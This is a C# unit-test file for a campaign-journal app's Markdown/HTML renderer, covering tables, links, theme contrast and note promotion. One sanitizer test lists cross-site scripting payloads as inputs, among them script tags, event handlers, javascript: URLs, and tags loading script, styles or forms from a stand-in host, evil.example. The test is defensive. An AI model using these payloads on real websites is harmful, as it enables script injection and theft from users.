using FractalStories.Campaigns;
using FractalStories.Components;
using Xunit;

namespace FractalStories.Tests;

/// <summary>Entries that are Markdown, HTML, plain text or a mix.</summary>
public class MarkupTests
{
    private static readonly IReadOnlyCollection<string> Dark = new Theme().Behind;
    private static readonly IReadOnlyCollection<string> Light = new Theme(Theme.Presets.First(p => p.Name == "Parchment").Colors).Behind;

    private const string Block = "<div class=\"stat-block\">\n\n### Marsh Hound\n\n**AC** 13, owned by [[Bran]]\n\n| STR | DEX |\n|:-:|:-:|\n| 14 | 12 |\n\n**Bite.** Bran knows it well.\n\n</div>";
    private const string Finds = "Finds:\n\n| d4 | Find |\n|:--|:--|\n| 1 | A rope |\n| 2 | Bran's knife |\n| 3 | Nothing |\n\nThat's all.";
    private const string Html = "<table>\n  <tr><th>Item</th><th>Price</th></tr>\n  <tr><td>Lamp &amp; oil</td><td>two silver coins</td></tr>\n</table>";

    private static (Campaign C, CampaignThread T) Setup()
    {
        var c = new Campaign { Slug = "t", Name = "Test" };
        var t = new CampaignThread { Key = "threads/a", Title = "Alpha" };
        c.Threads.AddRange([t, new() { Key = "threads/b", Title = "Bran", Type = ThreadType.Npc, Color = "#ff7fae" }]);
        return (c, t);
    }

    private static string Show(string text, IReadOnlyCollection<string>? behind = null) =>
        Links.Html(Setup().C, text, (_, f) => $"/{f.Count}", p => "--who:#ff7fae", behind: behind ?? Dark);

    private static (PromoteResult Result, Entry Note, Campaign C) Take(string text, string from, string to)
    {
        var (c, t) = Setup();
        var note = Journal.Write(c, t, text)!;
        var start = note.Text.IndexOf(from, StringComparison.Ordinal);
        return (Journal.Promote(c, t, note, start, note.Text.IndexOf(to, start, StringComparison.Ordinal) + to.Length, FactState.Prepped), note, c);
    }

    [Fact]
    public void Tables_and_blocks_show_with_links_and_names_in_them()
    {
        foreach (var text in new[] { Block, Finds, "<table><tr><td>[[Bran]] and Bran</td></tr></table>" }) Assert.Contains("<table>", Show(text));
        var html = Show(Block);
        Assert.Contains("<div class=\"stat-block\">", html);
        Assert.Contains("class=\"wiki tinted\"", html);
        Assert.Contains("class=\"mention tinted\"", html);
        Assert.Contains("mention tinted", Show(Finds));
        html = Show("<table><tr><td>[[Bran]] and Bran</td></tr></table>");
        Assert.Contains("class=\"wiki tinted\"", html);
        Assert.Contains("class=\"mention tinted\"", html);
        Assert.Contains(">her</a></td>", Show("| a |\n|---|\n| [[Bran\\|her]] |"));
    }

    [Theory]
    [InlineData("Rolls:\n| a | b |\n|---|---|\n| 1 | 2 |\nMore text.", true)]
    [InlineData("One | two\nthree", false)]
    [InlineData("| no | rule |\n| under | it |", false)]
    public void A_table_can_touch_the_text_around_it(string text, bool table)
    {
        var html = Show(text);
        Assert.Equal(table, html.Contains("<table>"));
        if (table) Assert.Contains("<p>More text.</p>", html);
    }

    [Theory]
    [InlineData("Roll <DC 15> or <3 or a < b", "Roll &lt;DC 15&gt; or &lt;3 or a &lt; b")]
    [InlineData("Tell <name>.\n\n<name>\n**bold**", "&lt;name&gt;\n<strong>bold</strong>")]
    [InlineData("a <!-- never closed", "a &lt;!-- never closed")]
    [InlineData("AT&T &amp; co", "AT&amp;T &amp; co")]
    [InlineData("    <p>Indented HTML</p>", "<p>Indented HTML</p>")]
    public void Plain_text_is_not_mistaken_for_html(string text, string expected) => Assert.Contains(expected, Show(text));

    /// <summary>Each of these tries to run a script, load something, or reach out of the entry.</summary>
    [Theory]
    [InlineData("<script>alert(1)</script>")]
    [InlineData("<script>\n\nalert(1)\n\n</script>\n\nok")]
    [InlineData("<SCRIPT SRC=//evil.example/x.js></SCRIPT>")]
    [InlineData("<img src=x onerror=alert(1)>")]
    [InlineData("<img src=\"https://evil.example/x.png\">")]
    [InlineData("![x](https://evil.example/x.png)")]
    [InlineData("![x](//evil.example/x.png)")]
    [InlineData("<img src=\"images/../../x\" srcset=\"https://evil.example/x.png 2x\">")]
    [InlineData("<div onclick=\"alert(1)\" onmouseover=alert(1)>x</div>")]
    [InlineData("<a href=\"javascript:alert(1)\">x</a> [x](javascript:alert(1)) <javascript:alert(1)>")]
    [InlineData("<a href=\"java&#115;cript:alert(1)\">x</a><a href=\"java\nscript:alert(1)\">x</a><a href=\"data:text/html,x\">x</a>")]
    [InlineData("<style>.bar{display:none} @import url(https://evil.example/x.css);</style>")]
    [InlineData("<link rel=stylesheet href=https://evil.example/x.css><base href=https://evil.example/><meta http-equiv=refresh content=0>")]
    [InlineData("<iframe src=https://evil.example></iframe><object data=x></object><embed src=x><video src=https://evil.example poster=x></video>")]
    [InlineData("<svg><script>alert(1)</script></svg><math><mi>x</mi></math>")]
    [InlineData("<form action=https://evil.example><input name=a><button formaction=x>x</button></form>")]
    [InlineData("<div style=\"position:fixed;inset:0;z-index:99;margin:-99px;margin-top:calc(0px - 9px);transform:scale(9);background:url(https://evil.example/x.png)\">x</div>")]
    [InlineData("<div style=\"background-image:url('https://evil.example');list-style:u\\72l(https://evil.example/x);--accent:red;display:none;opacity:0\">x</div>")]
    [InlineData("<div class=\"mud-overlay bar work stat-block\" id=\"blazor-error-ui\" data-at=\"0\" data-entry=\"x\" data-draw=\"true\">x</div>")]
    [InlineData("<p title='\"><script>alert(1)</script>'>x</p>")]
    [InlineData("```x\" onclick=\"alert(1)\n<script>\n```")]
    [InlineData("[x](/a \"\\\" onclick=alert(1)\") [[Bran\" onclick=\"x]]")]
    public void Html_from_someone_else_cannot_do_anything(string text)
    {
        foreach (var html in new[] { Show(text), Links.JournalHtml(Setup().C, text, (_, _) => "/p", _ => "/e", behind: Dark) })
        {
            // What the browser would make of it: every tag, with its attributes.
            var tags = Markup.Tag().Matches(html).Where(m => m.Groups["name"].Success).ToList();
            Assert.Equal(html.Count(ch => ch == '<'), tags.Count);
            foreach (var tag in tags)
            {
                Assert.DoesNotContain(tag.Groups["name"].Value, (string[])["script", "style", "link", "meta", "base", "iframe", "object", "embed", "video", "svg", "math", "form", "input", "button"]);
                var attributes = System.Text.RegularExpressions.Regex.Matches(tag.Groups["more"].Value, "([\\w-]+)(?:=\"([^\"]*)\")?").ToDictionary(m => m.Groups[1].Value, m => m.Groups[2].Value);
                Assert.DoesNotContain(attributes.Keys, k => k.StartsWith("on") || k is "id" or "srcset" or "data-entry" or "data-draw" or "action");
                if (attributes.TryGetValue("src", out var src)) Assert.StartsWith("/image/t/", src);
                if (attributes.TryGetValue("href", out var href)) Assert.Matches("^(/|https?://)", href);
                if (attributes.TryGetValue("style", out var style)) Assert.DoesNotMatch("position|url|z-index|transform|calc|none|opacity|:-|--accent:", style);
                if (attributes.TryGetValue("class", out var css)) Assert.DoesNotMatch("mud-|bar|work", css);
            }
        }
    }

    [Fact]
    public void What_was_left_out_is_said_and_the_rest_stays()
    {
        var html = Show("<html><head><title>T</title>\n\n<style>\nbody{color:red}\n\np{}\n</style></head>\n<body>\n\n<p>Kept.</p>\n\n<svg><path d=\"M0\"/>\n\n<text>gone</text></svg>\n\nAlso kept.</body></html>");
        Assert.Contains("Kept.", html);
        Assert.Contains("Also kept.", html);
        Assert.Contains("A drawing was left out", html);
        Assert.DoesNotContain("gone", html);
        Assert.DoesNotContain("color:red", html);
        Assert.Contains("href=\"https://a.example/x.png\" target=\"_blank\" rel=\"noopener noreferrer\">Picture on a.example: A map</a>", Show("![A map](https://a.example/x.png)"));
        Assert.Contains("<img src=\"/image/t/a.png\" alt=\"A map\" width=\"200\">", Show("<img src=images/a.png alt='A map' width=200>"));
    }

    [Fact]
    public void Colors_in_an_entry_can_be_read_in_every_theme()
    {
        foreach (var behind in new[] { Dark, Light })
        foreach (var ink in new[] { "black", "white", "#777", "rgb(200, 30, 30)" })
        {
            var html = Show($"<p style=\"color:{ink}\">x</p>", behind);
            Assert.True(Shade.Worst(System.Text.RegularExpressions.Regex.Match(html, "color:(#\\w{6})").Groups[1].Value, behind) >= Shade.Enough, html);
            // On a background of its own, that is what counts.
            var own = System.Text.RegularExpressions.Regex.Match(Show($"<div style=\"background:#fffbe6\"><b style=\"color:{ink}\">x</b></div>", behind), "<b style=\"color:(#\\w{6})").Groups[1].Value;
            Assert.True(Shade.Contrast(own, "#fffbe6") >= Shade.Enough);
        }
        Assert.Contains("class=\"own-ground\" style=\"background-color:#ffffff;color:#062324\"", Show("<div style=\"background:white\">x</div>"));
        Assert.Contains("color:var(--accent)", Show("<p style=\"color: var(--accent)\">x</p>"));
        Assert.DoesNotContain("style", Show("<p style=\"color:rgba(0,0,0,.1);background:linear-gradient(red,blue)\">x</p>"));
    }

    [Theory]
    [InlineData(Block)]
    [InlineData(Finds)]
    [InlineData(Html)]
    [InlineData("> <div>In a **quote**</div>\n> more\n\n1. a\n   <b>b</b> c")]
    [InlineData("Rolls\n| a | b *c* d |\n|---|---|\n|1|  spaced  |\nend")]
    public void Every_piece_of_text_knows_its_place_in_the_file(string text)
    {
        var html = Links.JournalHtml(Setup().C, text, (_, _) => "/p", _ => "/e", behind: Dark);
        var pieces = System.Text.RegularExpressions.Regex.Matches(html, "data-at=\"(\\d+)\"(?! data-len)[^>]*>([^<]*)<");
        Assert.NotEmpty(pieces);
        foreach (System.Text.RegularExpressions.Match m in pieces)
        {
            var shown = System.Net.WebUtility.HtmlDecode(m.Groups[2].Value);
            Assert.Equal(shown, text.Substring(int.Parse(m.Groups[1].Value), shown.Length));
        }
    }

    [Fact]
    public void One_cell_can_be_taken()
    {
        var (r, note, _) = Take(Finds, "A rope", "A rope");
        Assert.Equal("A rope", r.Made!.Text);
        Assert.Contains($"| 1 | ~~A rope~~ [[{r.Made.Id}]] |", note.Text);
        (r, note, _) = Take(Html, "two silver", "two silver");
        Assert.Contains($"<td><del>two silver</del> [[{r.Made!.Id}]] coins</td>", note.Text);
        Assert.Equal("two silver", Journal.OldWords(note, r.Made));
    }

    [Fact]
    public void Several_cells_take_their_rows_with_the_heading()
    {
        var (r, note, c) = Take(Finds, "2 |", "knife");
        Assert.Equal("| d4 | Find |\n|:--|:--|\n| 2 | Bran's knife |", r.Made!.Text);
        Assert.Contains($"| ~~2~~ [[{r.Made.Id}]] | ~~Bran's knife~~ [[{r.Made.Id}]] |", note.Text);
        Assert.Contains("| 1 | A rope |", note.Text);
        // Said once for the row, and Claude gets the rest of the table.
        Assert.Single(System.Text.RegularExpressions.Regex.Matches(Links.JournalHtml(c, note.Text, (_, _) => "/p", _ => "/e"), "→ Now prep"));
        Assert.DoesNotContain("knife", Links.Remaining(note.Text));
        Assert.Contains("| 3 | Nothing |", Links.Remaining(note.Text));
    }

    [Theory]
    [InlineData(Finds, "d4", "Nothing", "| d4 | Find |\n|:--|:--|\n| 1 | A rope |\n| 2 | Bran's knife |\n| 3 | Nothing |")]
    [InlineData("Before.\n\n" + Block + "\n\nAfter.", "Marsh", "well.", Block)]
    [InlineData("Before.\n\n" + Html + "\n\nAfter.", "Lamp", "two silver", Html)]
    [InlineData("<div><p>One <b>two</b></p><p>Three</p><p>Four</p></div>", "One", "Three", "<p>One <b>two</b></p><p>Three</p>")]
    [InlineData("Some <b>bold words</b> here.", "Some", "bold", "Some <b>bold words</b>")]
    public void A_table_or_block_is_taken_whole_and_only_once(string text, string from, string to, string words)
    {
        var (r, note, c) = Take(text, from, to);
        Assert.Null(r.Problem);
        Assert.Equal(words, r.Made!.Text);
        Assert.Single(Links.TakenIn(note.Text));
        Assert.Equal(words, Journal.OldWords(note, r.Made));
        Assert.Equal([r.Made], Journal.Became(c, note));
        Assert.DoesNotContain(Links.Said(words), Links.Said(Links.Remaining(note.Text)));
        var html = Links.JournalHtml(c, note.Text, (_, _) => "/p", _ => "/e", behind: Dark);
        Assert.Contains("class=\"taken\"", html);
        Assert.Contains("→ Now prep", html);
        // Every word that was there is still in the file.
        Assert.Contains(words, note.Text);
        Assert.NotNull(Journal.Promote(c, c.Threads[0], note, 0, note.Text.Length, FactState.Idea).Problem);
        Assert.False(Journal.CanPromoteAll(note));
    }

    [Fact]
    public void Links_in_html_count_and_follow_a_new_name()
    {
        var (c, t) = Setup();
        Journal.Write(c, t, "<table><tr><td>[[Bran]]</td></tr></table>");
        var bran = c.Threads[1];
        Assert.Single(Links.To(c, bran));
        Links.Rename(c, bran, "Brannoc");
        Assert.Equal("<table><tr><td>[[Brannoc]]</td></tr></table>", t.Entries[0].Text);
    }

    [Fact]
    public void Titles_use_the_words_and_claude_gets_the_table_with_its_lines()
    {
        Assert.Equal("Marsh Hound AC 13, owned by Bran STR DEX 14 12 Bite. Bran knows it well.", Links.Said(Block));
        Assert.Equal("Plain words", Links.Said("Plain words"));
        var (c, t) = Setup();
        ThreadEditor.AddIdea(c, t, Finds, "gm");
        ThreadEditor.AddIdea(c, t, "Two\nlines", "gm");
        Assert.EndsWith("finds-d4-find-1-a-rope-2-brans-knife-3", t.Entries[0].Id);
        var brief = Brief.Ideation(c, t);
        Assert.Contains("\n    | 1 | A rope |\n    | 2 | Bran's knife |\n", brief);
        Assert.Contains("- Two lines (", brief);
    }

    [Fact]
    public void Every_look_is_drawn_from_the_theme()
    {
        var css = File.ReadAllText(Path.Combine(AppContext.BaseDirectory, "..", "..", "..", "..", "app", "wwwroot", "app.css"));
        foreach (var look in Markup.Looks) Assert.Contains($".prose .{look} {{", css);
    }
}
